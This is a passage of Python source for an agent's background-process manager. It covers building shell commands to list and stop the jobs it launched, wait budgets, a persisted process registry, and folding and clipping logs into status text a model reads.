    # conversation ever started (7s for ten).
    return (
        "N=$(date +%s); "
        f"for p in {d}/*/; do "
        '[ -d "$p" ] || continue; '
        "p=${p%/}; h=${p##*/}; "
        'P=; [ -f "$p/run.pid" ] && read -r P < "$p/run.pid"; '
        f'if [ -n "$P" ] && {_alive("$P")}; then A=1; else A=0; fi; '
        'X=; [ -f "$p/run.exit" ] && read -r X < "$p/run.exit"; '
        'K=0; [ -f "$p/run.killed" ] && K=1; '
        'T=; [ -f "$p/run.started" ] && read -r T < "$p/run.started"; '
        'echo "P $h $A ${X:--} $K ${T:-0} $N"; '
        "C=; L=; "
        'if [ -f "$p/cmd.sh" ]; then '
        'while [ ${#C} -lt 200 ] && { IFS= read -r L || [ -n "$L" ]; }; do C="$C$L "; L=; done '
        '< "$p/cmd.sh"; fi; '
        'echo "C $h $C"; '
        "done; "
        f"stat -c 'S %Y %s %n' {d}/*/out.log 2>/dev/null "
        f"|| stat -f 'S %m %z %N' {d}/*/out.log 2>/dev/null; true"
    )


def parse_discover(output: str) -> dict[str, dict[str, Any]]:
    """Read a listing back: the same facts a sweep gives, plus the command.

    Unparseable lines are skipped. This reads a directory that other versions of
    this code may have written, so a shape we do not recognise means one process
    we cannot describe, never a failure.
    """
    found: dict[str, dict[str, Any]] = {}
    # Each log's modification time and size, from the one stat at the end:
    # `S <mtime> <bytes> <path>`, the path last since it may hold spaces.
    logs: dict[str, str] = {}
    for line in output.splitlines():
        bits = line.split(" ", 3)
        if len(bits) == 4 and bits[0] == "S" and bits[1].isdigit() and bits[2].isdigit():
            parts = re.split(r"[\\/]", bits[3].rstrip())
            if len(parts) >= 2:
                logs[parts[-2]] = f"{bits[1]} {bits[2]}"
    for line in output.splitlines():
        bits = line.split(" ", 2)
        if len(bits) < 2:
            continue
        kind, handle = bits[0], bits[1]
        # A directory name, so anything at all: see HANDLE.
        if not HANDLE.fullmatch(handle):
            continue
        if kind == "P":
            rest = bits[2] if len(bits) > 2 else ""
            # Five facts, the log's two from the stat; seven when a listing still
            # carries them on the line, as it did before.
            if len(rest.split()) == 5:
                rest = f"{rest} {logs.get(handle, '0 0')}"
            facts = parse_sweep(f"{handle} {rest}")
            if handle in facts:
                found.setdefault(handle, {}).update(facts[handle])
        elif kind == "C":
            found.setdefault(handle, {})["command"] = (bits[2] if len(bits) > 2 else "").strip()[
                :200
            ]
    return {h: v for h, v in found.items() if "running" in v}


def parse_sweep(output: str) -> dict[str, dict[str, Any]]:
    """Read a sweep back. Unparseable lines are skipped, never raised on."""
    found: dict[str, dict[str, Any]] = {}
    for line in output.splitlines():
        bits = line.split()
        if len(bits) != 8:
            continue
        handle, alive, exit_code, killed, started, now, mtime, out_bytes = bits
        began, clock, touched = _as_int(started) or 0, _as_int(now) or 0, _as_int(mtime) or 0
        found[handle] = {
            # The exit file is written last, so it settles it whatever the pid
            # says: a wrapper left a zombie by a PID 1 that does not reap, or one
            # still compacting the log once more after the command, under Git
            # Bash for a few hundred milliseconds.
            "running": alive == "1" and exit_code == "-",
            "exit_code": None if exit_code == "-" else _as_int(exit_code),
            "killed": killed == "1",
            "elapsed_s": max(0, clock - began) if began else 0,
            "idle_s": max(0, clock - touched) if touched else 0,
            "out_bytes": _as_int(out_bytes) or 0,
        }
    return found


def _as_int(value: str) -> int | None:
    try:
        return int(value)
    except ValueError:
        return None


def block_seconds(asked: float, default: float) -> float:
    """How long a call may block, whatever the model asked for.

    An upper bound has to exist here and not only on the explicit wait: without
    it `run_command(..., timeout=7200)` blocks for two hours and walks straight
    past the waiting budget, which only ever saw `check_command`. A remote backend's
    own ceiling might catch it there; nothing would catch it locally.
    """
    chosen = asked if asked > 0 else default
    return max(1.0, min(chosen, MAX_BLOCK_S))


def wait_allowance(state: dict[str, Any] | None, asked: int) -> tuple[int, int]:
    """How long this call may wait, and what is left afterwards.

    The budget is per conversation and lives in the same persisted state as the
    processes, so it survives the turn that spent it.
    """
    asked = max(0, min(asked, MAX_WAIT_S))
    spent = 0
    if isinstance(state, dict):
        raw = state.get(WAIT_BUDGET_KEY)
        spent = raw if isinstance(raw, int) else 0
    remaining = max(0, WAIT_BUDGET_S - spent)
    return min(asked, remaining), remaining


def spend_wait(state: dict[str, Any] | None, seconds: int) -> None:
    """Charge the budget for time **actually** spent, never for time asked for.

    The allowance is an upper bound, and a wait ends the moment the command does
    — waiting 300s for something that takes two costs two. Charging the
    allowance instead would let a handful of quick checks exhaust the budget, and
    the model would be refused a wait it had never really had.
    """
    if not isinstance(state, dict) or seconds <= 0:
        return
    raw = state.get(WAIT_BUDGET_KEY)
    state[WAIT_BUDGET_KEY] = (raw if isinstance(raw, int) else 0) + seconds


def build_kill(record: ProcessRecord, grace: int = DEFAULT_GRACE_S) -> str:
    """Stop the process group, and record that *we* did.

    Takes a record, never a pid — which is why this needs no approval of its
    own: it can only reach what we started. A signature, not a policy.

    The group, not the process: a benchmark forks workers.

    The recorded pid is checked alive *and still in the recorded group* first.
    Without `setsid` the group leader is a shell that exited long ago, so the
    group id is a pid that could have been reused.

    The outcome is written here, not by the process: both a plain `echo $? >`
    and a version with a TERM trap were measured writing **`exited 0`** after
    being killed, and a model reading that would report success.
    """
    d = shlex.quote(record.dir)
    return (
        f"PID=$(cat {d}/run.pid 2>/dev/null); PGID=$(cat {d}/run.pgid 2>/dev/null); "
        f'if [ -n "$PID" ] && [ -n "$PGID" ] && [ ! -f {d}/run.exit ] && {_alive("$PID")} && '
        f'[ "$({_pgid_of("$PID")} | tr -d \' \')" = "$PGID" ]; then '
        f'kill -TERM -"$PGID" 2>/dev/null; sleep {grace}; kill -KILL -"$PGID" 2>/dev/null; '
        f'echo "[stopped by the agent at $(date -u +%Y-%m-%dT%H:%M:%SZ)]" >> {d}/out.log; '
        f"echo killed > {d}/run.killed; echo stopped; "
        f'else echo "not running"; fi'
    )


# --------------------------------------------------------------------------- #
# Reading it back
# --------------------------------------------------------------------------- #

_META_LINE = re.compile(r"^([a-z_]+)=(-?\d+)$")
_REASON_LINE = re.compile(r"^reason=(\w+)$")


@dataclass
class _Chunks:
    out_head: str = ""
    out_tail: str = ""
    err_head: str = ""
    err_tail: str = ""


def _split(text: str, handle: str) -> tuple[dict[str, int], _Chunks]:
    m = _markers(handle)
    if m["META"] not in text:
        return {}, _Chunks()

    body = text.split(m["META"], 1)[1]
    body = body.split(m["END"], 1)[0]

    sections: list[str] = [body]
    for key in ("OUT_HEAD", "OUT_TAIL", "ERR_HEAD", "ERR_TAIL"):
        head, _, rest = sections[-1].partition(m[key])
        sections[-1] = head
        sections.append(rest)

    meta: dict[str, int] = {}
    for line in sections[0].splitlines():
        stripped = line.strip()
        found = _META_LINE.match(stripped)
        if found:
            meta[found.group(1)] = int(found.group(2))
            continue
        reason = _REASON_LINE.match(stripped)
        if reason and reason.group(1) != "none":
            meta["_reason_" + reason.group(1)] = 1

    # Each chunk carries the newline this module's `echo` added after it.
    def clean(chunk: str) -> str:
        return chunk[1:] if chunk.startswith("\n") else chunk

    return meta, _Chunks(
        out_head=clean(sections[1])[:-1] if sections[1] else "",
        out_tail=clean(sections[2])[:-1] if sections[2] else "",
        err_head=clean(sections[3])[:-1] if sections[3] else "",
        err_tail=clean(sections[4])[:-1] if sections[4] else "",
    )


def _stitch(head: str, tail: str, total: int) -> tuple[str, int]:
    """Put a head and a tail back together, exactly when they overlap.

    Three cases, and only the third loses anything: the file fits in the head;
    the file fits in head plus tail, so the overlap can be removed by arithmetic
    and the result is byte-exact; or it does not, and the gap is reported rather
    than hidden.
    """
    if total <= 0:
        return "", 0
    if total <= len(head.encode("utf-8", "replace")) or not tail:
        return head, 0
    head_bytes = len(head.encode("utf-8", "replace"))
    tail_bytes = len(tail.encode("utf-8", "replace"))
    missing = total - head_bytes - tail_bytes
    if missing <= 0:
        # They overlap: drop from the tail what the head already showed.
        overlap = -missing
        return head + tail[overlap:], 0
    # A real gap. Both ends are kept and the hole is named: the head says what
    # the run was doing, and the tail is where a failure is. Returning the head
    # alone — which this did at first — throws away the half that explains the
    # exit code.
    return f"{head}\n\n{gap_note(missing)}\n\n{tail}", missing


def parse_report(output: str, record: ProcessRecord, *, from_cursor: bool) -> ProcessState:
    """Turn one shell report into a state. Never raises.

    A malformed report means the observation is lost, which costs a poll. Raising
    would cost the conversation, and the shell involved is running on a machine
    we do not control.
    """
    meta, chunks = _split(output, record.handle)
    if not meta:
        return ProcessState(handle=record.handle, running=True, log_path=f"{record.dir}/out.log")

    now = meta.get("now", 0)
    started = meta.get("started_at", 0)
    out_bytes = meta.get("out_bytes", 0)
    err_bytes = meta.get("err_bytes", 0)
    last_touch = max(meta.get("out_mtime", 0), meta.get("err_mtime", 0))

    cut = meta.get("out_cut", 0)
    if from_cursor:
        out, omitted = chunks.out_tail, max(0, out_bytes - record.cursor - len(chunks.out_tail))
        err = chunks.err_tail
    elif cut:
        # The middle is gone from the disk, not merely unsent, so there is
        # nothing to stitch: the two ends come from two different files now.
        out = (
            f"{chunks.out_head}\n\n"
            f"... [{cut} bytes dropped to keep the log under its size cap] ...\n\n"
            f"{chunks.out_tail}"
        )
        omitted = cut
        err, _ = _stitch(chunks.err_head, chunks.err_tail, err_bytes)
    else:
        out, omitted = _stitch(chunks.out_head, chunks.out_tail, out_bytes)
        err, _ = _stitch(chunks.err_head, chunks.err_tail, err_bytes)

    return ProcessState(
        handle=record.handle,
        # Alive *and* no exit file. The wrapper outlives the command by a
        # moment — it writes the exit code, then compacts the log one last time
        # — and asking only the pid reports a finished command as running for
        # that window. Which half is authoritative is not symmetric: an exit
        # code means it is over, whatever else is still tidying up.
        running=bool(meta.get("alive", 0)) and "exit_code" not in meta,
        exit_code=meta.get("exit_code"),
        killed=bool(meta.get("killed", 0)),
        killed_by_lifetime=bool(meta.get("_reason_lifetime", 0)),
        elapsed_s=max(0, now - started) if started else 0,
        idle_s=max(0, now - last_touch) if last_touch else 0,
        out_bytes=out_bytes,
        err_bytes=err_bytes,
        out_lines=meta.get("out_lines", 0),
        err_lines=meta.get("err_lines", 0),
        out=out,
        err=err,
        omitted_bytes=max(0, omitted),
        log_path=f"{record.dir}/out.log",
    )


def registry(state: dict[str, Any] | None, *, home: str = HOME) -> dict[str, ProcessRecord]:
    """The conversation's processes, read out of ``state``, each in *home*.

    Follows ``CompactionRecord``: a malformed entry is dropped rather than
    raised on. Losing one costs the ability to poll that process — its files are
    still on disk — while raising would make a resumed conversation unusable.
    """
    if not isinstance(state, dict):
        # Not only "absent". This is read from whatever the conversation store
        # handed back — a different process wrote it, possibly a different
        # version — and from front-ends that keep their own idea of state. A
        # shape we do not recognise means no processes, never an exception.
        return {}
    out: dict[str, ProcessRecord] = {}
    entries = state.get("background_processes")
    if not isinstance(entries, dict):
        return {}
    for handle, raw in entries.items():
        try:
            out[handle] = ProcessRecord.model_validate(raw).model_copy(update={"home": home})
        except Exception:
            continue
    return out


# How many records a conversation keeps, finished ones included. Records are
# small, but `state` is re-serialised after every event of every turn, so an
# unbounded list of them is a cost paid continuously for information nobody will
# read again. Well above the live cap, so nothing still running is ever at risk.
MAX_RECORDS = 32


def refresh(
    state: dict[str, Any] | None, observed: dict[str, dict[str, Any]], *, home: str = HOME
) -> list[ProcessRecord]:
    """Fold a sweep back into the registry and return what is still alive, each in
    *home*, as `registry` reads them.

    The cap is enforced against the live count, which is only as fresh as the
    last time anybody looked — and nothing looks on its own. So a conversation
    that started several commands and never checked them refused to start
    another one forever. The fix is to check *before refusing*: one call, only
    on the path that was about to fail.
    """
    known = registry(state)
    for handle, record in known.items():
        seen = observed.get(handle)
        if seen is not None and not seen["running"]:
            record.finished = True
        remember(state, record)
    prune(state)
    return [r for r in registry(state, home=home).values() if not r.finished]


def prune(state: dict[str, Any] | None) -> None:
    """Drop the oldest finished records once there are too many.

    Insertion order is the age order: dicts keep it, and a JSON round trip keeps
    it too. Only finished records are ever dropped — losing a live one would
    orphan a running process, which is the failure this module exists to avoid.
    """
    if not isinstance(state, dict):
        return
    entries = state.get("background_processes")
    if not isinstance(entries, dict) or len(entries) <= MAX_RECORDS:
        return
    known = registry(state)
    droppable = [h for h, r in known.items() if r.finished]
    for handle in droppable[: len(entries) - MAX_RECORDS]:
        entries.pop(handle, None)


def remember(state: dict[str, Any] | None, record: ProcessRecord) -> None:
    if not isinstance(state, dict):
        return
    state.setdefault("background_processes", {})[record.handle] = record.model_dump()


# --------------------------------------------------------------------------- #
# Turning it into text a model reads
# --------------------------------------------------------------------------- #

# What one observation may cost. Far below the 20 000 that `ToolUseContextManager`
# clips tool results to by default, and deliberately: following a long run must
# not be the thing that fills the window and triggers a compaction. The whole log
# stays one `grep` away.
POLL_CHARS = 4_000


def collapse_repeats(text: str) -> str:
    """Fold runs of the same line into one.

    A retry loop, a warning printed once per item, a progress line that a
    non-terminal turned into one line per update: thousands of identical lines
    that say one thing. The count is kept because "it printed this 3412 times"
    is itself the diagnosis.
    """
    return fold_repeats(text)[0]


def fold_repeats(text: str) -> tuple[str, list[tuple[int, int]]]:
    """``collapse_repeats``, with what each line of the result stands for in ``text``.

    Each line of the result comes with the number of lines of ``text`` it stands
    for, as ``grep -n`` and ``sed`` count them (newlines), and their characters, so
    a range of the folded text can be named by the lines of the log it came from.
    A piece ended by a carriage return or another separator is a line here but not
    there, and stands for no line of its own.
    """
    pieces = text.splitlines(keepends=True)
    if len(pieces) < 3:
        return text, line_weights(text)
    out: list[str] = []
    weights: list[tuple[int, int]] = []
    previous: str | None = None
    run: list[tuple[int, int]] = []

    def close_run() -> None:
        if len(run) == 1:
            # Two in a row are shown as two: a count of 2 says less than the line.
            out.append(previous or "")
            weights.append(run[0])
        elif run:
            out.append(f"    ... (x {len(run) + 1})")
            weights.append((sum(w[0] for w in run), sum(w[1] for w in run)))

    for index, piece in enumerate(pieces):
        line = (piece.splitlines() or [""])[0]
        counts = piece.endswith("\n") or index == len(pieces) - 1
        weight = (1 if counts else 0, len(piece))
        if line == previous:
            run.append(weight)
            continue
        close_run()
        previous, run = line, []
        out.append(line)
        weights.append(weight)
    close_run()
    return "\n".join(out), weights


def line_weights(text: str) -> list[tuple[int, int]]:
    """Each newline-separated line of ``text`` as one line, with its characters."""
    if not text:
        return []
    lines = text.split("\n")
    if text.endswith("\n"):
        lines.pop()
        return [(1, len(line) + 1) for line in lines]
    return [(1, len(line) + 1) for line in lines[:-1]] + [(1, len(lines[-1]))]


def cut_head(text: str, budget: int) -> str:
    """The longest start of ``text`` within ``budget`` that ends at a line boundary."""
    if budget <= 0:
        return ""
    if len(text) <= budget:
        return text
    newline = text.rfind("\n", 0, budget + 1)
    if newline < 0:
        return text[:budget]
    return text[: newline + 1]


def cut_tail(text: str, budget: int) -> str:
    """The longest end of ``text`` within ``budget`` that starts at a line boundary."""
    if budget <= 0:
        return ""
    if len(text) <= budget:
        return text
    start = len(text) - budget
    newline = text.find("\n", start - 1)
    if newline < 0:
        return text[start:]
    return text[newline + 1 :]


def cut_note(
    omitted: int,
    label: str = "output",
    *,
    first_line: int = 0,
    last_line: int = 0,
    total_lines: int = 0,
    log_path: str = "",
) -> str:
    """What is missing between the two ends of a cut output, and where the rest is.

    The line range is given only when the full output's line count is known, and the
    log path only when the full output is still on disk there. The last error of a
    long output is in the tail far more often than the first is in the head, so the
    note says how to reach the middle: search the log, or print the range by line.
    """
    what = f"characters of {label}" if label else "characters"
    where = ""
    if total_lines and first_line and last_line >= first_line:
        where = f" (lines {first_line:,}-{last_line:,} of {total_lines:,})"
    note = f"[{omitted:,} {what} omitted{where}"
    if log_path:
        note += (
            f". Full output: {log_path}. Search it with `grep -n PATTERN {log_path}`, "
            f"or print a range with `sed -n 'START,ENDp' {log_path}`"
        )
    return note + "]"


def clip(text: str, limit: int = POLL_CHARS, *, tail_only: bool) -> tuple[str, int]:
    """Cut text to size, keeping more of the end than the start.

    `tail_only` is the difference between the two things this is used for. A
    command that has finished is read for *what happened*: the head has the
    invocation and the setup, the tail has the failure, and both are wanted — a
    third from the start and two thirds from the end, cut on line boundaries. A
    command still running is read for *where it is now*, and the start of an
    increment is of no interest at all.
    """
    if len(text) <= limit:
        return text, 0
    if tail_only:
        return text[-limit:], len(text) - limit
    head, tail = clip_ends(text, limit)
    return head + "\n…\n" + tail, len(text) - len(head) - len(tail)


def clip_ends(text: str, limit: int) -> tuple[str, str]:
    """The two ends ``clip`` keeps of a text over ``limit``: a third and two thirds."""
    head_budget = limit // 3
    return cut_head(text, head_budget), cut_tail(text, limit - head_budget)


def gap_note(missing: int) -> str:
    """The line ``_stitch`` puts where a log's head and tail do not meet."""
    return f"... [{missing} bytes omitted] ..."


_GAP_LINE = re.compile(r"^\.\.\. \[\d+ bytes omitted\] \.\.\.$", re.MULTILINE)


def describe_cut(
    text: str,
    head: str,
    tail: str,
    *,
    weights: list[tuple[int, int]] | None = None,
    label: str = "output",
    total_lines: int = 0,
    total_chars: int = 0,
    log_path: str = "",
    ends_with_newline: bool = True,
) -> str:
    """The note for ``text`` cut to its ``head`` and ``tail``: what is left out, and where.

    ``text`` is what was cut (folded or not), ``weights`` what each of its lines
    stands for in the log (``fold_repeats``; one line each when None), and
    ``total_lines`` the log's line count from ``wc -l``, which does not count a last
    line without a newline (``ends_with_newline`` says whether the log has one).
    The line range is counted from the start of the log for the head and from its
    end for the tail, and is left out when either end crosses a gap in what was
    read back of the log (``_stitch``), since nothing on the far side of the gap
    can be numbered.
    """
    weights = line_weights(text) if weights is None else weights
    head_lines = head.count("\n")
    head_chars = sum(w[1] for w in weights[:head_lines]) + len(head) - (head.rfind("\n") + 1)
    start = len(text) - len(tail)
    tail_line = text.count("\n", 0, start)
    whole = start == 0 or text[start - 1] == "\n"
    after = weights[tail_line if whole else tail_line + 1 :]
    tail_chars = sum(w[1] for w in after) + (0 if whole else len(text[start:].split("\n", 1)[0]))
    crosses_gap = bool(_GAP_LINE.search(head) or _GAP_LINE.search(tail))
    if crosses_gap:
        head_chars, tail_chars = len(head), len(tail)
    omitted = max(0, (total_chars or len(text)) - head_chars - tail_chars)
    first = last = total = 0
    if total_lines and not crosses_gap:
        total = total_lines + (0 if ends_with_newline else 1)
        first = sum(w[0] for w in weights[:head_lines]) + 1
        last = total - sum(w[0] for w in after)
    return cut_note(
        omitted, label, first_line=first, last_line=last, total_lines=total, log_path=log_path
    )


def _one_line(command: str, limit: int = 80) -> str:
    flat = " ".join(command.split())
    return flat if len(flat) <= limit else flat[: limit - 1] + "…"


def tail_line(text: str) -> str:
    """The last line worth showing from a chunk of output.

    For a progress display, which wants one line rather than a screenful. Blank
    lines are skipped: a run that just printed a separator has not stopped
    saying anything, and showing an empty line would read as if it had.
    """
    for line in reversed(text.splitlines()):
        if line.strip():
            return line.strip()[:160]
    return ""


def _duration(seconds: int) -> str:
    if seconds < 60:
        return f"{seconds}s"
    if seconds < 3600:
        return f"{seconds // 60}m{seconds % 60:02d}s"
    return f"{seconds // 3600}h{(seconds % 3600) // 60:02d}m"


def _size(n: int) -> str:
    if n < 1024:
        return f"{n} B"
    if n < 1024 * 1024:
        return f"{n / 1024:.0f} KB"
    return f"{n / (1024 * 1024):.1f} MB"


def _body(
    text: str,
    label: str,
    *,
    tail_only: bool,
    omitted_bytes: int = 0,
    log_path: str = "",
    total_lines: int = 0,
    total_chars: int = 0,
) -> str:
    """One stream, folded, clipped, and honest about what is missing."""
    folded, weights = fold_repeats(text)
    shown, dropped = clip(folded, tail_only=tail_only)
    if not shown.strip():
        return ""
    note = ""
    total_missing = dropped + omitted_bytes
    if total_missing:
        if tail_only or not log_path or not dropped:
            note = f" ({_size(total_missing)} not shown — grep the log for the rest)"
        else:
            head, tail = clip_ends(folded, POLL_CHARS)
            cut = describe_cut(
                folded,
                head,
                tail,
                weights=weights,
                label="",
                total_lines=total_lines,
                total_chars=total_chars or len(text) + omitted_bytes,
                log_path=log_path,
                ends_with_newline=text.endswith("\n"),
            )
            note = f" ({cut[1:-1]})"
    return f"{label}{note}:\n{shown.rstrip()}"


def describe(state: ProcessState, *, following: bool, command: str = "") -> str:
    """The text a model reads about one process.

    **Named by what it runs, not by its handle.** A handle is a pid by another
    name, and leading with it taught the model to lead with it too: people were
    shown tables of hex strings to describe "the benchmark". It comes last, and
    labelled, because it is only for calling these tools and for `/stop`.

    Then the facts, which are small and are what a decision is made on: alive or
    not, how long it has been, and — the one that makes "stuck for ten minutes"
    sayable at all — how long since it last said anything.
    """
    name = f"`$ {_one_line(command)}`" if command else f"`{state.handle}`"

    if state.killed_by_lifetime:
        head = (
            f"{name} — stopped by the maximum runtime limit after "
            f"{_duration(state.elapsed_s)}. It had not finished."
        )
    elif state.killed:
        head = f"{name} — stopped, after {_duration(state.elapsed_s)}."
    elif not state.running:
        head = (
            f"{name} — finished with exit code {state.exit_code} "
            f"after {_duration(state.elapsed_s)}."
        )
    else:
        head = (
            f"{name} — still running after {_duration(state.elapsed_s)}, "
            f"last output {_duration(state.idle_s)} ago, "
            f"{_size(state.out_bytes)} written.\n"
            f"It keeps running whatever you do next. Check it again with "
            f'check_command("{state.handle}"), stop it with '
            f'stop_command("{state.handle}").\n'
            f"Full log (read it with tail or grep through run_command): {state.log_path}"
        )
    if command:
        head += f"\n(handle `{state.handle}` — for these tools, and for the person's /stop)"

    label = "new output" if following else "output"
    parts = [head]
    body = _body(
        state.out,
        label,
        tail_only=following,
        omitted_bytes=state.omitted_bytes,
        log_path=state.log_path,
        total_lines=state.out_lines,
        total_chars=state.out_bytes,
    )
    if body:
        parts.append(body)
    errors = _body(
        state.err,
        "errors",
        tail_only=following,
        log_path=state.error_log_path,
        total_lines=state.err_lines,
        total_chars=state.err_bytes,
    )
    if errors:
        parts.append(errors)
    if len(parts) == 1 and state.running:
        parts.append("(nothing new since the last check)")
    return "\n\n".join(parts)
